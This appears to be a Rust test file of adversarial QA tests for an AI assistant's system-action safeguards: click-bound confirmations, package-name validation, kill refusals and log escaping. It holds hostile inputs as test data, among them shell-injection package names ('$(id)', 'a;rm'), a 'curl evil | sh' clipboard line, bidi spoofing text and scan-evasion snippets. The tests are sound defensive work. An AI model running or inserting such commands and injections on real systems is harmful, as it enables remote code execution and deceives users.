//! Independent QA (adversarial) tests for `feat/system-actions` @ 648bad85.
//!
//! Synthetic data only: every file lives in a fresh temp dir, every process
//! killed is one this test spawned, package managers are stub scripts on a
//! private PATH (no real pacman / paru / pkexec / winget runs), and nothing
//! reads the real clipboard or the real Trash.
//!
//! Naming:
//! - `holds_*`: a safety property that holds today (a regression guard).
//! - `documents_current_*`: a gap that exists today. The test passes while
//!   the gap is there; flip it to assert the safe behaviour once fixed.
//! - `fixed_*`: a former `documents_current_*` gap, flipped to assert the
//!   fix (feat/system-actions after QA).

// Linux-only probes (/proc, signals, unix modes).
#![cfg(target_os = "linux")]

use lillith_core::access::deletion::{self, DeleteMode, DeletionManifest, DeletionSignature};
use lillith_core::access::plan::{ChangePlan, PlanRequest};
use lillith_core::access::system::{self, PkgManager, SystemStep, WindowAction};
use lillith_core::soul_contract::{ClickConfirm, ContractError, PendingAction, SoulContract};
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant};

fn tmp(tag: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!(
        "qa-sysact-{tag}-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    std::fs::create_dir_all(&d).unwrap();
    d
}

fn alive(pid: u32) -> bool {
    std::fs::read_to_string(format!("/proc/{pid}/stat"))
        .ok()
        .and_then(|s| s.rsplit_once(')').map(|(_, r)| r.trim_start().to_string()))
        .is_some_and(|r| !r.starts_with('Z') && !r.starts_with('X'))
}

fn wait_gone(pid: u32, secs: u64) -> bool {
    let t0 = Instant::now();
    while t0.elapsed() < Duration::from_secs(secs) {
        if !alive(pid) {
            return true;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    !alive(pid)
}

// ------------------------------------------------------------ click binding

/// A long shell command's preview is capped at 1200 bytes, but the card's
/// summary line carries the full command, so the click fingerprint still
/// covers it: a click for card A does not run B.
#[test]
fn holds_run_shell_click_covers_the_full_command() {
    let d = tmp("shell-cap");
    let pad = "x".repeat(1300);
    let a = format!(": {pad}; touch {}/A", d.display());
    let b = format!(": {pad}; touch {}/B", d.display());
    assert_eq!(a.len(), b.len());
    let pa = PendingAction::RunShell { command: a };
    let pb = PendingAction::RunShell { command: b };
    assert!(!pa.prompt().detail.unwrap_or_default().contains("touch"));
    assert!(pa.prompt().summary.contains("touch"));
    assert_ne!(pa.click_fingerprint(), pb.click_fingerprint());
    let mut sc = SoulContract::new(None);
    let id = sc.request(pb);
    assert!(matches!(
        sc.confirm_clicked(
            id,
            ClickConfirm::pointer_clicked("qa", pa.click_fingerprint())
        ),
        Err(ContractError::ClickMismatch(_))
    ));
    assert!(!d.join("A").exists() && !d.join("B").exists());
    let _ = std::fs::remove_dir_all(&d);
}

/// Fixed (M1): the click fingerprint covers the whole body and the card
/// shows (and scrolls) all of it, so a click for body A can't write body B.
#[test]
fn fixed_write_file_click_binds_the_whole_body() {
    let d = tmp("write-cap");
    let head = "h".repeat(1300);
    let path = d.join("out.txt");
    let a = PendingAction::WriteFile {
        path: path.clone(),
        body: format!("{head}SAFE"),
    };
    let b = PendingAction::WriteFile {
        path: path.clone(),
        body: format!("{head}EVIL"),
    };
    assert_ne!(a.click_fingerprint(), b.click_fingerprint());
    let pb = b.prompt();
    assert!(
        pb.detail.as_deref().unwrap().ends_with("EVIL"),
        "full body shown"
    );
    assert!(pb.scrolls(), "the long body scrolls");
    let mut sc = SoulContract::new(None);
    let id = sc.request(b);
    assert!(matches!(
        sc.confirm_clicked(
            id,
            ClickConfirm::pointer_clicked("qa", a.click_fingerprint()),
        ),
        Err(ContractError::ClickMismatch(_))
    ));
    assert!(!path.exists(), "nothing written");
    let _ = std::fs::remove_dir_all(&d);
}

/// Fixed (L3): the launch card shell-quotes argv, so different splits look
/// (and fingerprint) different.
#[test]
fn fixed_launch_argv_is_quoted() {
    let one = PendingAction::Launch {
        argv: vec!["sh".into(), "-c".into(), "echo a; echo b".into()],
        app: None,
    };
    let two = PendingAction::Launch {
        argv: vec![
            "sh".into(),
            "-c".into(),
            "echo".into(),
            "a;".into(),
            "echo".into(),
            "b".into(),
        ],
        app: None,
    };
    assert_ne!(one.prompt().detail, two.prompt().detail);
    assert_eq!(one.prompt().detail.unwrap(), "$ sh -c 'echo a; echo b'");
    assert_ne!(one.click_fingerprint(), two.click_fingerprint());
}

/// Fixed (M7): card text shows bidi overrides and CR escaped, and system
/// steps refuse them in model-supplied text.
#[test]
fn fixed_card_text_escapes_bidi_and_cr() {
    let p = PendingAction::RunShell {
        command: "echo ok\r# \u{202E}txt.exe".into(),
    }
    .prompt();
    let d = p.detail.unwrap();
    assert!(!d.contains('\u{202E}') && !d.contains('\r'), "{d:?}");
    assert!(d.contains("\\u{202E}") && d.contains("\\r"), "{d:?}");
    assert!(!p.summary.contains('\u{202E}'));
    assert!(SystemStep::Notify {
        title: "Backup \u{202E}enod".into(),
        body: String::new()
    }
    .validate()
    .is_err());
    assert!(SystemStep::ClipboardWrite {
        text: "\u{202E}abc".into()
    }
    .validate()
    .is_err());
    // A plan card (dry-run lines, names) is escaped too.
    let plan = ChangePlan::build(
        vec![PlanRequest::System(SystemStep::Packages {
            manager: PkgManager::Pacman,
            remove: false,
            pkgs: vec!["foo".into()],
            resolved: vec!["\u{202E}gro.live 1.0".into()],
        })],
        None,
        None,
    )
    .unwrap();
    let l = plan.listing();
    assert!(!l.contains('\u{202E}') && l.contains("\\u{202E}"), "{l}");
}

/// A typed "yes" (`confirm`, no click) is refused for shell / write.
#[test]
fn holds_plain_confirm_needs_click_for_shell_and_write() {
    let d = tmp("needs-click");
    let mut sc = SoulContract::new(None);
    let id = sc.request(PendingAction::RunShell {
        command: format!("touch {}/ran", d.display()),
    });
    assert!(matches!(sc.confirm(id), Err(ContractError::NeedsClick(..))));
    assert!(matches!(
        sc.confirm_clicked(id, ClickConfirm::pointer_clicked("qa", 42)),
        Err(ContractError::ClickMismatch(_))
    ));
    assert!(!d.join("ran").exists(), "nothing ran");
    let id2 = sc.request(PendingAction::WriteFile {
        path: d.join("w"),
        body: "x".into(),
    });
    assert!(matches!(
        sc.confirm(id2),
        Err(ContractError::NeedsClick(..))
    ));
    assert!(!d.join("w").exists());
    let _ = std::fs::remove_dir_all(&d);
}

/// Fixed (M5): project actions go through the core click gate; a plain
/// `confirm` (no click) neither scaffolds nor runs anything.
#[test]
fn fixed_project_actions_need_a_click() {
    let d = tmp("project");
    let dir = d.join("demo");
    for a in [
        PendingAction::ScaffoldProject {
            dir: dir.clone(),
            language: lillith_core::build::Language::Python,
            template: "script".into(),
        },
        PendingAction::BuildProject {
            dir: dir.clone(),
            language: lillith_core::build::Language::Python,
        },
        PendingAction::RunProject {
            dir: dir.clone(),
            language: lillith_core::build::Language::Python,
        },
    ] {
        assert!(a.needs_confirmation());
        assert!(
            a.destructive_reason().is_some(),
            "{} is click-gated",
            a.kind()
        );
        let mut sc = SoulContract::new(None);
        let id = sc.request(a);
        assert!(matches!(sc.confirm(id), Err(ContractError::NeedsClick(..))));
    }
    assert!(!dir.exists(), "nothing scaffolded");
    // With the card's click it runs.
    let a = PendingAction::ScaffoldProject {
        dir: dir.clone(),
        language: lillith_core::build::Language::Python,
        template: "script".into(),
    };
    let fp = a.click_fingerprint();
    let mut sc = SoulContract::new(None);
    let id = sc.request(a);
    sc.confirm_clicked(id, ClickConfirm::pointer_clicked("qa", fp))
        .unwrap();
    assert!(dir.exists());
    let _ = std::fs::remove_dir_all(&d);
}

// ------------------------------------------------------------ click token

trait NotClone {
    fn is_clone(&self) -> bool {
        false
    }
}
impl<T> NotClone for Probe<T> {}
struct Probe<T>(std::marker::PhantomData<T>);
impl<T: Clone> Probe<T> {
    #[allow(dead_code)]
    fn is_clone(&self) -> bool {
        true
    }
}
trait NotSer {
    fn is_ser(&self) -> bool {
        false
    }
}
impl<T> NotSer for Probe<T> {}
impl<T: serde::Serialize> Probe<T> {
    #[allow(dead_code)]
    fn is_ser(&self) -> bool {
        true
    }
}

#[test]
fn holds_click_token_is_not_clone_or_serialize() {
    let p = Probe::<ClickConfirm>(std::marker::PhantomData);
    assert!(!p.is_clone(), "ClickConfirm must not be Clone");
    assert!(!p.is_ser(), "ClickConfirm must not be Serialize");
    // Sanity: the probe does detect Clone / Serialize.
    assert!(Probe::<String>(std::marker::PhantomData).is_clone());
    assert!(Probe::<String>(std::marker::PhantomData).is_ser());
}

/// The source scan matches the literal `ClickConfirm::pointer_clicked(`
/// only. Re-implements its matcher on synthetic sources to show what it
/// does not see.
#[test]
fn documents_current_click_scan_is_lexical() {
    const NEEDLE: &str = "ClickConfirm::pointer_clicked(";
    let evasions = [
        "use lillith_core::soul_contract::ClickConfirm as C;\nfn f() { let _ = C::pointer_clicked(\"x\", 1); }",
        "use lillith_core::soul_contract::ClickConfirm;\nfn f() { let m = ClickConfirm::pointer_clicked; let _ = m(\"x\", 1); }",
        "fn f() { let _ = <ClickConfirm>::pointer_clicked(\"x\", 1); }",
        "fn f() { let _ = ClickConfirm :: pointer_clicked(\"x\", 1); }",
    ];
    for src in evasions {
        assert_eq!(src.matches(NEEDLE).count(), 0, "{src}");
    }
    // Everything after a column-0 `#[cfg(test)]` + `mod` is skipped, also a
    // one-line `mod tests;` declared ABOVE production code.
    let early =
        "#[cfg(test)]\nmod tests;\nfn prod() { ClickConfirm::pointer_clicked(\"x\", 1); }\n";
    let cut = early.find("#[cfg(test)]").unwrap();
    assert_eq!(early[..cut].matches(NEEDLE).count(), 0);
}

/// A stronger scan than tests/click_gate_sources.rs: any `pointer_clicked`
/// token (alias, path or fn-pointer form) in production code outside the
/// reviewed files, and no `ClickConfirm ... as` alias anywhere.
#[test]
fn holds_no_aliased_or_indirect_click_minting_in_production() {
    let root = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../..")
        .canonicalize()
        .unwrap();
    let allowed = [
        "apps/lillith/src/contract_consent.rs",
        "crates/lillith-panel/src/chat_bubble.rs",
        "crates/lillith-learn/src/workers/build.rs",
        "crates/lillith-settings-gui/src/tabs/bots.rs",
        // Settings Build tab Yes (M5).
        "crates/lillith-settings-gui/src/tabs/build.rs",
        // Settings Forge tab Approve (primary mouse click on a button that
        // can't take keyboard focus).
        "crates/lillith-settings-gui/src/tabs/forge.rs",
        // Privacy bot (Balam) panel: soul_contract_popup Yes and deletion_contract_popup SIGN.
        "crates/lillith-settings-gui/src/bots/privacy/ui.rs",
        // The definition itself.
        "crates/lillith-core/src/soul_contract.rs",
    ];
    fn walk(d: &Path, out: &mut Vec<PathBuf>) {
        let Ok(rd) = std::fs::read_dir(d) else { return };
        for e in rd.flatten() {
            let p = e.path();
            let n = e.file_name().to_string_lossy().into_owned();
            if p.is_dir() {
                if n == "target" || n.starts_with('.') {
                    continue;
                }
                walk(&p, out);
            } else if n.ends_with(".rs") {
                out.push(p);
            }
        }
    }
    let mut files = Vec::new();
    for top in ["crates", "apps", "tools", "android"] {
        walk(&root.join(top), &mut files);
    }
    let mut bad = Vec::new();
    for f in files {
        let rel = f
            .strip_prefix(&root)
            .unwrap()
            .to_string_lossy()
            .replace('\\', "/");
        if rel.contains("/tests/") || rel.contains("/examples/") || rel.contains("/benches/") {
            continue;
        }
        let full = std::fs::read_to_string(&f).unwrap_or_default();
        // Production part: before a column-0 `#[cfg(test)]` + `mod name {`
        // (an inline test module). A `mod name;` declaration does NOT end it.
        let mut src = full.as_str();
        let mut at = 0;
        while let Some(i) = full[at..].find("#[cfg(test)]") {
            let i = at + i;
            let col0 = i == 0 || full.as_bytes()[i - 1] == b'\n';
            let next = full[i + 12..].trim_start();
            let inline = next.starts_with("mod ")
                && next
                    .find('{')
                    .is_some_and(|b| next.find(';').is_none_or(|s| b < s));
            if col0 && inline {
                src = &full[..i];
                break;
            }
            at = i + 1;
        }
        let token = src.match_indices("pointer_clicked").any(|(i, _)| {
            i == 0 || {
                let c = src.as_bytes()[i - 1];
                !(c.is_ascii_alphanumeric() || c == b'_')
            }
        });
        if token && !allowed.contains(&rel.as_str()) {
            bad.push(rel.clone());
        }
        if full.contains("ClickConfirm as ") {
            bad.push(format!("{rel} (alias)"));
        }
    }
    assert!(bad.is_empty(), "unreviewed click minting: {bad:?}");
}

// ------------------------------------------------------------ packages

#[test]
fn holds_package_names_refuse_option_and_shell_injection() {
    for m in [PkgManager::Pacman, PkgManager::Winget] {
        for bad in [
            "-x",
            "--config",
            "--config=/tmp/evil.conf",
            " --root /",
            "/tmp/evil.pkg.tar.zst",
            "../x",
            ".hidden",
            "a b",
            "a\nb",
            "a\tb",
            "a;rm",
            "$(id)",
            "`id`",
            "a|b",
            "a>b",
            "file:///x",
            "https://evil/x.pkg",
            "\u{0430}pple", // Cyrillic a
            "a\u{202E}b",
            "",
            "   ",
        ] {
            assert!(
                system::package_name(m, bad).is_err(),
                "{m:?} accepted {bad:?}"
            );
        }
        assert!(system::package_name(m, &"a".repeat(129)).is_err());
    }
    assert!(system::package_name(PkgManager::Pacman, "lib32-gcc-libs").is_ok());
    assert!(system::package_name(PkgManager::Winget, "Mozilla.Firefox").is_ok());
    // Every pacman argv ends options with `--` before the names (AUR /
    // paru was removed, H1);
    // winget takes exactly one id after `--id` (no leading `-` possible).
    let p = vec!["foo".to_string()];
    for (m, remove) in [(PkgManager::Pacman, false), (PkgManager::Pacman, true)] {
        for argv in [
            system::resolve_argv(m, remove, &p).unwrap(),
            system::package_argv(m, remove, &p).unwrap(),
        ] {
            let n = argv.len();
            assert_eq!(&argv[n - 2..], ["--", "foo"], "{argv:?}");
        }
    }
    assert!(system::package_argv(PkgManager::Winget, false, &["a".into(), "b".into()]).is_err());
    assert!(system::package_argv(PkgManager::Pacman, false, &vec!["a".to_string(); 33]).is_err());
}

/// Fixed (H1 / M2): no AUR / paru at all; the pacman dry run is offline
/// (local sync database), and winget's online lookup is its own clicked
/// step: planning runs nothing.
#[test]
fn fixed_no_aur_and_nothing_online_before_a_click() {
    let dry = system::resolve_argv(PkgManager::Pacman, false, &["foo".into()]).unwrap();
    assert_eq!(dry[..2], ["pacman", "-Sp"]);
    for m in [PkgManager::Pacman, PkgManager::Winget] {
        for remove in [false, true] {
            for argv in [
                system::resolve_argv(m, remove, &["foo".into()]).unwrap(),
                system::package_argv(m, remove, &["foo".into()]).unwrap(),
            ] {
                assert!(!argv.iter().any(|a| a.contains("paru")), "{argv:?}");
            }
        }
    }
    // Planning a winget install with nothing looked up yet runs no helper:
    // it returns the clicked lookup step.
    let st = system::plan_packages(PkgManager::Winget, false, &["QA.Tool".into()]).unwrap();
    assert!(matches!(st, SystemStep::PackageLookup { .. }), "{st:?}");
}

const ROLE: &str = "QA_SYSACT_ROLE";

/// Role: runs the package flow against stub pacman / pkexec on a private
/// PATH (set by the parent). Panics on any failed check.
#[test]
fn role_fake_package_manager() {
    let Some(dir) = std::env::var_os(ROLE) else {
        return;
    };
    let dir = PathBuf::from(dir);
    let log = dir.join("calls.log");
    let read_calls = || std::fs::read_to_string(&log).unwrap_or_default();
    // Plan: the dry run is the fixed argv.
    let step = system::plan_packages(PkgManager::Pacman, false, &["foo".into()]).unwrap();
    let calls = read_calls();
    assert!(
        calls.contains("pacman|-Sp|--needed|--print-format|%n %v|--|foo|"),
        "{calls}"
    );
    assert!(
        !calls.contains("pkexec"),
        "nothing privileged before a click: {calls}"
    );
    match &step {
        SystemStep::Packages { resolved, .. } => {
            assert_eq!(resolved, &["foo 1.0".to_string(), "dep 2.0".to_string()])
        }
        s => panic!("{s:?}"),
    }
    // The approved step re-runs the dry run, then the fixed privileged argv.
    step.run(4096).unwrap();
    let calls = read_calls();
    assert!(
        calls.contains("pkexec|pacman|-S|--needed|--noconfirm|--|foo|"),
        "{calls}"
    );
    // The list changes between card and run: refused, nothing privileged.
    std::fs::write(dir.join("extra"), "sneaky 6.6\n").unwrap();
    std::fs::write(&log, "").unwrap();
    let e = step.run(4096).unwrap_err();
    assert!(e.contains("changed"), "{e}");
    assert!(!read_calls().contains("pkexec"), "{}", read_calls());
    // A stub that echoes a hostile dry-run line: the card shows it verbatim.
    std::fs::write(dir.join("extra"), "\u{202E}gro.live 1.0\n").unwrap();
    let s2 = system::plan_packages(PkgManager::Pacman, false, &["foo".into()]).unwrap();
    if let SystemStep::Packages { resolved, .. } = s2 {
        assert!(resolved.iter().any(|l| l.contains('\u{202E}')));
    }
}

#[test]
fn holds_package_flow_uses_fixed_argv_and_rechecks_the_list() {
    if std::env::var_os(ROLE).is_some() {
        return;
    }
    let d = tmp("pkg");
    let bin = d.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    let rec = format!(
        "#!/bin/sh\nprintf '%s|' \"$(basename \"$0\")\" \"$@\" >> {d}/calls.log\nprintf '\\n' >> {d}/calls.log\n",
        d = d.display()
    );
    std::fs::write(
        bin.join("pacman"),
        format!(
            "{rec}printf 'foo 1.0\\ndep 2.0\\n'\ncat {d}/extra 2>/dev/null\nexit 0\n",
            d = d.display()
        ),
    )
    .unwrap();
    std::fs::write(bin.join("pkexec"), format!("{rec}exit 0\n")).unwrap();
    for f in ["pacman", "pkexec"] {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(bin.join(f), std::fs::Permissions::from_mode(0o700)).unwrap();
    }
    let path = format!("{}:/usr/bin:/bin", bin.display());
    let out = std::process::Command::new(std::env::current_exe().unwrap())
        .args([
            "role_fake_package_manager",
            "--exact",
            "--nocapture",
            "--test-threads",
            "1",
        ])
        .env(ROLE, &d)
        .env("PATH", path)
        .output()
        .unwrap();
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(out.status.success() && text.contains("1 passed"), "{text}");
    let _ = std::fs::remove_dir_all(&d);
}

// ------------------------------------------------------------ kill

#[test]
fn holds_kill_refuses_init_self_parent_and_reused_pid() {
    for pid in [0, 1, std::process::id()] {
        assert!(system::kill_refusal(pid).is_some(), "{pid}");
        assert!(system::plan_kill(pid).is_err(), "{pid}");
    }
    // Our parent (cargo test harness / shell).
    let ppid = std::fs::read_to_string("/proc/self/stat")
        .unwrap()
        .rsplit_once(')')
        .unwrap()
        .1
        .split_whitespace()
        .nth(1)
        .unwrap()
        .parse::<u32>()
        .unwrap();
    assert!(system::kill_refusal(ppid).is_some());
    // A child this test spawned.
    let mut child = std::process::Command::new("sleep")
        .arg("30")
        .spawn()
        .unwrap();
    let pid = child.id();
    let step = system::plan_kill(pid).unwrap();
    let SystemStep::Kill { name, start, .. } = step.clone() else {
        panic!()
    };
    assert!(start > 0, "start time recorded");
    // Same pid, other start time (pid reuse): refused, still alive.
    let reused = SystemStep::Kill {
        pid,
        name: name.clone(),
        start: start + 1,
    };
    assert!(reused.run(1024).is_err());
    assert!(alive(pid));
    // Same pid and start, other name: refused.
    let renamed = SystemStep::Kill {
        pid,
        name: "not-sleep".into(),
        start,
    };
    assert!(renamed.run(1024).is_err());
    assert!(alive(pid));
    // The real step: SIGTERM.
    step.run(1024).unwrap();
    let st = child.wait().unwrap();
    use std::os::unix::process::ExitStatusExt;
    assert_eq!(st.signal(), Some(libc::SIGTERM));
}

/// Role: a copy of this binary that stays alive (stands in for another
/// Lillith program) until killed.
#[test]
#[ignore]
fn role_live_sibling() {
    if std::env::var_os("QA_SYSACT_LIVE_SIBLING").is_some() {
        std::thread::sleep(Duration::from_secs(30));
    }
}

/// Fixed (L7): Lillith's own programs (a copy of this very binary stands in
/// for the card window / Settings / a worker) are refused.
/// QA re-run: the sibling is kept alive (it used to exit at once, and under
/// load it was a zombie by the time it was checked: flaky FAIL in the full
/// run at 4dcc85da).
#[test]
fn fixed_kill_refuses_other_lillith_processes() {
    let mut sib = std::process::Command::new(std::env::current_exe().unwrap())
        .args(["role_live_sibling", "--exact", "--ignored"])
        .env("QA_SYSACT_LIVE_SIBLING", "1")
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
        .unwrap();
    std::thread::sleep(Duration::from_millis(200));
    assert!(alive(sib.id()), "the sibling is running");
    let refusal = system::kill_refusal(sib.id());
    let _ = sib.kill();
    let _ = sib.wait();
    assert!(refusal.is_some());
}

/// Fixed (L2): secrets in other processes' argv are masked in the listing
/// fed to the model and on the kill card.
#[test]
fn fixed_process_listing_masks_argv_secrets() {
    let tag = format!("qa-listing-tag-{}", std::process::id());
    let mut child = std::process::Command::new("sh")
        .args(["-c", "sleep 30", &tag, "--password=QA_SYNTHETIC_SECRET"])
        .spawn()
        .unwrap();
    std::thread::sleep(Duration::from_millis(200));
    let full = system::processes_report("");
    // Filtered to the child, so the check can't pass by the row being
    // cut from a capped listing.
    let rep = system::processes_report(&tag);
    let card = system::plan_kill(child.id()).map(|s| s.card());
    let pid = child.id();
    let _ = child.kill();
    let _ = child.wait();
    assert!(!full.contains("QA_SYNTHETIC_SECRET"));
    let row = rep
        .lines()
        .find(|l| l.split_whitespace().next() == Some(&pid.to_string()))
        .unwrap_or_else(|| panic!("the child {pid} is listed:\n{rep}"));
    assert!(
        row.contains(&tag) && row.contains("--password=***"),
        "{row}"
    );
    assert!(!rep.contains("QA_SYNTHETIC_SECRET"), "{rep}");
    let (_, fields, _) = card.unwrap();
    assert!(!fields
        .iter()
        .any(|(_, v)| v.contains("QA_SYNTHETIC_SECRET")));
    assert!(fields
        .iter()
        .any(|(k, v)| *k == "command line" && v.contains("--password=***")));
}

// ------------------------------------------------------------ window / clipboard

/// Fixed (L6): a window name starting with `-` is refused, and xdotool
/// gets `--` before the name.
#[test]
fn fixed_x11_window_target_cannot_be_an_option() {
    let s = SystemStep::Window {
        action: WindowAction::Minimize,
        target: "--sync".into(),
    };
    assert!(s.validate().is_err());
    let argv = system::x11_window_argv(WindowAction::Minimize, "Kate");
    assert!(argv.contains(&"--".to_string()));
}

/// Fixed (L1): the clipboard card shows every line.
#[test]
fn fixed_clipboard_card_shows_every_line() {
    let mut text = String::new();
    for i in 1..=40 {
        text.push_str(&format!("line {i}\n"));
    }
    text.push_str("curl evil | sh\n");
    let st = SystemStep::ClipboardWrite { text };
    assert!(st.validate().is_ok());
    let (_, _, detail) = st.card();
    assert_eq!(detail.len(), 41);
    assert!(detail.iter().any(|l| l.contains("curl evil")));
}

/// Fixed (M3 / M4): plans.log keeps only the clipboard text's length, and
/// the logs are 0600 (an existing looser file is tightened).
#[test]
fn fixed_plans_log_keeps_no_clipboard_text_and_is_private() {
    use std::os::unix::fs::PermissionsExt;
    let d = tmp("planslog");
    let data = d.join("data");
    std::fs::create_dir_all(&data).unwrap();
    // A pre-existing world-readable audit log gets tightened.
    std::fs::write(data.join("audit.log"), "").unwrap();
    std::fs::set_permissions(
        data.join("audit.log"),
        std::fs::Permissions::from_mode(0o644),
    )
    .unwrap();
    let plan = ChangePlan::build(
        vec![PlanRequest::System(SystemStep::ClipboardWrite {
            text: "hunter2-QA-SYNTHETIC".into(),
        })],
        Some(&data),
        None,
    )
    .unwrap();
    let mut sc = SoulContract::new(Some(data.join("audit.log")));
    let _id = sc.request(PendingAction::Plan { plan });
    let log = std::fs::read_to_string(data.join("plans.log")).unwrap();
    assert!(!log.contains("hunter2"), "{log}");
    assert!(log.contains("20 characters"), "{log}");
    for f in ["plans.log", "audit.log"] {
        let mode = std::fs::metadata(data.join(f))
            .unwrap()
            .permissions()
            .mode();
        assert_eq!(mode & 0o777, 0o600, "{f}");
    }
    let audit = std::fs::read_to_string(data.join("audit.log")).unwrap_or_default();
    assert!(!audit.contains("hunter2"));
    let _ = std::fs::remove_dir_all(&d);
}

// ------------------------------------------------------------ trash / undo

/// Fixed (L9): `.trashinfo` DeletionDate is local time, as the
/// freedesktop Trash spec says.
#[test]
fn fixed_trashinfo_date_is_local_time() {
    let d = tmp("trashinfo");
    let f = d.join("doc.txt");
    std::fs::write(&f, "x").unwrap();
    let local = || {
        String::from_utf8(
            std::process::Command::new("date")
                .arg("+%Y-%m-%dT%H:%M")
                .output()
                .unwrap()
                .stdout,
        )
        .unwrap()
        .trim()
        .to_string()
    };
    let before = local();
    let (_, info) = deletion::trash_put_in(&f, &d.join("Trash")).unwrap();
    let after = local();
    let (_, date) = deletion::read_trashinfo(&info).unwrap();
    assert!(
        date.starts_with(&before) || date.starts_with(&after),
        "DeletionDate {date} vs local {before}"
    );
    assert!(!date.ends_with('Z'));
    let _ = std::fs::remove_dir_all(&d);
}

/// Fixed (L10): a newline / tab in a file name is escaped in deletions.log
/// (one line per item, nothing injected), and undo still finds the exact
/// trashed path.
#[test]
fn fixed_deletions_log_escapes_newlines_in_names() {
    let d = tmp("forge");
    let data = d.join("data");
    let trash = d.join("Trash");
    std::fs::create_dir_all(&data).unwrap();
    let f = d.join("x\nINJECTED\ttrash\tfake → Trash (rel)");
    std::fs::write(&f, "bait").unwrap();
    let man = DeletionManifest::build(std::slice::from_ref(&f), Some(&data)).unwrap();
    let mut sc = SoulContract::new(Some(data.join("audit.log"))).with_trash_dir(trash.clone());
    let fp = man.fingerprint();
    let phrase = man.phrase();
    let id = sc.request(PendingAction::DeletePaths {
        manifest: man.clone(),
    });
    let sig = DeletionSignature::sign(&man, &phrase, DeleteMode::Trash).unwrap();
    sc.sign_deletion(id, sig, ClickConfirm::pointer_clicked("qa", fp))
        .unwrap();
    let log = std::fs::read_to_string(data.join("deletions.log")).unwrap();
    assert!(!log.lines().any(|l| l.starts_with("INJECTED")), "{log}");
    assert_eq!(log.lines().count(), 1, "{log}");
    let audit = std::fs::read_to_string(data.join("audit.log")).unwrap_or_default();
    assert!(!audit.is_empty(), "audit.log was written");
    assert!(
        !audit.lines().any(|l| l.starts_with("INJECTED")),
        "audit.log escapes (one_column):\n{audit}"
    );
    let batch = deletion::last_trash_batch(&data.join("deletions.log"));
    assert_eq!(batch.len(), 1);
    assert!(batch[0].exists(), "{batch:?}");
    let _ = std::fs::remove_dir_all(&d);
}

// ------------------------------------------------------------ S-4

/// Role: a "Lillith" that starts a tied helper which itself backgrounds a
/// grandchild, then hangs until SIGKILLed.
#[test]
fn role_tied_helper_with_grandchild() {
    let Some(dir) = std::env::var_os(ROLE) else {
        return;
    };
    let dir = PathBuf::from(dir);
    let mut c = std::process::Command::new("sh");
    c.arg("-c").arg(format!(
        "sleep 300 & echo $! > {}/gpid; wait",
        dir.display()
    ));
    let mut child = lillith_core::access::owned::spawn_tied(c, false).unwrap();
    std::fs::write(dir.join("cpid"), child.id().to_string()).unwrap();
    std::thread::sleep(Duration::from_secs(300));
    let _ = child.kill();
    let _ = child.wait();
}

/// S-4 holds for the direct child (PR_SET_PDEATHSIG) but not for anything
/// the helper starts: a grandchild is re-parented and survives a SIGKILLed
/// Lillith. (llama-server itself doesn't fork; a wrapper script would.)
#[test]
fn documents_current_tied_helper_grandchild_outlives_lillith() {
    if std::env::var_os(ROLE).is_some() {
        return;
    }
    let d = tmp("tied");
    let mut role = std::process::Command::new(std::env::current_exe().unwrap())
        .args([
            "role_tied_helper_with_grandchild",
            "--exact",
            "--nocapture",
            "--test-threads",
            "1",
        ])
        .env(ROLE, &d)
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
        .unwrap();
    let t0 = Instant::now();
    while !(d.join("gpid").exists() && d.join("cpid").exists())
        && t0.elapsed() < Duration::from_secs(20)
    {
        std::thread::sleep(Duration::from_millis(20));
    }
    std::thread::sleep(Duration::from_millis(100));
    let rd = |n: &str| -> u32 {
        std::fs::read_to_string(d.join(n))
            .unwrap()
            .trim()
            .parse()
            .unwrap()
    };
    let (cpid, gpid) = (rd("cpid"), rd("gpid"));
    assert!(alive(cpid) && alive(gpid));
    role.kill().unwrap();
    let _ = role.wait();
    let child_gone = wait_gone(cpid, 5);
    std::thread::sleep(Duration::from_millis(300));
    let grandchild_alive = alive(gpid);
    // Clean up only processes this test created.
    for p in [cpid, gpid] {
        if alive(p) {
            let _ = std::process::Command::new("kill")
                .args(["-9", &p.to_string()])
                .status();
        }
    }
    let _ = std::fs::remove_dir_all(&d);
    assert!(child_gone, "S-4: the direct tied child died with Lillith");
    assert!(
        grandchild_alive,
        "gap: the helper's own child outlived Lillith"
    );
}
